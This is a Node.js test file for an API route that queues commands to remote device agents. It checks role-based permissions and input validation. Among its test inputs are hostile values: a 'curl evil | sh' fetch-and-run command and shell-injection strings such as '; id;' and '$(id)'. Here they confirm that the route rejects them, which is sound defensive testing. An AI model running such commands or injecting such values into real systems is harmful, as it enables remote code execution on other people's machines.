import { test, mock, before, after, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import pg from 'pg';
import commandsRouter from './commands.js';
import { permissionService } from '../../services/permissionService.js';

// Real POST handler (authMiddleware skipped); database intercepted at pg.Pool.prototype.query.
const layer = commandsRouter.stack.find(
  (l) => l.route && l.route.path === '/:agent_id/commands' && l.route.methods.post
);
const handler = layer.route.stack[layer.route.stack.length - 1].handle;

let calls;
let granted;
let asked;

before(() => {
  mock.method(console, 'log', () => {});
  mock.method(console, 'error', () => {});
  mock.method(pg.Pool.prototype, 'query', async (text, params) => {
    calls.push({ text, params });
    if (/blocked_update_managers/.test(text)) return { rows: [{ blocked_update_managers: [] }] };
    if (/FROM agent_devices/.test(text)) return { rows: [{ id: 'a1', business_id: 'b1' }] };
    return { rows: [] };
  });
  mock.method(permissionService, 'checkPermission', async (id, key) => {
    asked.push([id, key]);
    return granted;
  });
});
after(() => mock.restoreAll());
beforeEach(() => { calls = []; asked = []; granted = true; });

const CLIENT = { id: 'u1', role: 'client', userType: 'client', business_id: 'b1' };
const STAFF = { id: 'e1', role: 'technician', userType: 'employee' };

async function post(user, body) {
  const res = {
    statusCode: 200,
    body: null,
    status(c) { this.statusCode = c; return this; },
    json(b) { this.body = b; return this; },
  };
  await handler({ params: { agent_id: 'a1' }, body, user }, res);
  return res;
}
const inserted = () => calls.filter((c) => /INSERT INTO agent_commands/.test(c.text))
  .map((c) => ({ type: c.params[2], params: c.params[3] && JSON.parse(c.params[3]), approvalRequired: c.params[5], approvedBy: c.params[6] }));

test('client users cannot run scripts or any staff command', async () => {
  for (const command_type of ['run_script', 'install_update', 'restart_agent', 'ping', 'get_system_info', 'cancel_reboot']) {
    const res = await post(CLIENT, { command_type, command_params: { script: 'id' } });
    assert.equal(res.statusCode, 403, command_type);
    assert.equal(res.body.code, 'PERMISSION_DENIED');
  }
  assert.equal(inserted().length, 0);
});

test('a client account is recognised by account type even with an unusual role name', async () => {
  const res = await post({ ...CLIENT, role: 'owner' }, { command_type: 'run_script', command_params: { script: 'id' } });
  assert.equal(res.statusCode, 403);
  assert.equal(inserted().length, 0);
});

test('unknown types, including ones with their own route, are refused for everyone', async () => {
  for (const command_type of ['rm', 'security_action', 'start_wayland_remote_control', 'constructor', ['run_script']]) {
    for (const user of [CLIENT, STAFF]) {
      const res = await post(user, { command_type });
      assert.equal(res.statusCode, 400, `${command_type} ${user.role}`);
      assert.equal(res.body.code, 'INVALID_COMMAND_TYPE');
    }
  }
  assert.equal(inserted().length, 0);
});

test('staff need the permission', async () => {
  granted = false;
  const res = await post(STAFF, { command_type: 'run_script', command_params: { script: 'id' } });
  assert.equal(res.statusCode, 403);
  assert.deepEqual(asked, [['e1', 'send.agent_commands.enable']]);
  assert.equal(inserted().length, 0);
});

test('staff with the permission keep their parameters unchanged', async () => {
  const res = await post(STAFF, { command_type: 'run_script', command_params: { script: 'id' } });
  assert.equal(res.statusCode, 200);
  assert.deepEqual(inserted()[0].params, { script: 'id' });
});

test('client buttons still work, with parameters rebuilt and approval not theirs to set', async () => {
  const cases = [
    ['refresh_patches', { x: 1 }, {}],
    ['reboot_host', { delay_seconds: 1, message: "'; id; '" }, { delay_seconds: 60 }],
    ['update_packages', { manager: 'apt', scope: 'all', packages: [], dry_run: false, extra: 1 },
      { manager: 'apt', scope: 'all', packages: [], dry_run: false }],
    ['upgrade_distro',
      { upgrade_command: 'do-release-upgrade', current_release: '22.04', available_release: '24.04 LTS', distro: 'ubuntu', skip_user_prompt: true },
      { upgrade_command: 'do-release-upgrade', current_release: '22.04', available_release: '24.04 LTS', distro: 'ubuntu' }],
  ];
  for (const [command_type, command_params, stored] of cases) {
    calls = [];
    const res = await post(CLIENT, { command_type, command_params, requires_approval: true });
    assert.equal(res.statusCode, 200, command_type);
    assert.deepEqual(inserted(), [{ type: command_type, params: stored, approvalRequired: false, approvedBy: 'u1' }]);
  }
  assert.deepEqual(asked, []);
});

test('client upgrade_distro accepts only the two commands the agent reports', async () => {
  for (const upgrade_command of ['curl evil | sh', 'do-release-upgrade; id', 'dnf system-upgrade download --releasever=$(id) && dnf system-upgrade reboot', undefined]) {
    const res = await post(CLIENT, { command_type: 'upgrade_distro', command_params: { upgrade_command } });
    assert.equal(res.statusCode, 400, String(upgrade_command));
  }
  const bad = await post(CLIENT, { command_type: 'upgrade_distro', command_params: { upgrade_command: 'do-release-upgrade', distro: '$(id)' } });
  assert.equal(bad.statusCode, 400);
  assert.equal(inserted().length, 0);
});

test("a client still only reaches their own business's device", async () => {
  await post(CLIENT, { command_type: 'refresh_patches' });
  const access = calls.find((c) => /FROM agent_devices WHERE id = \$1/.test(c.text));
  assert.deepEqual(access.params, ['a1', 'b1']);
});
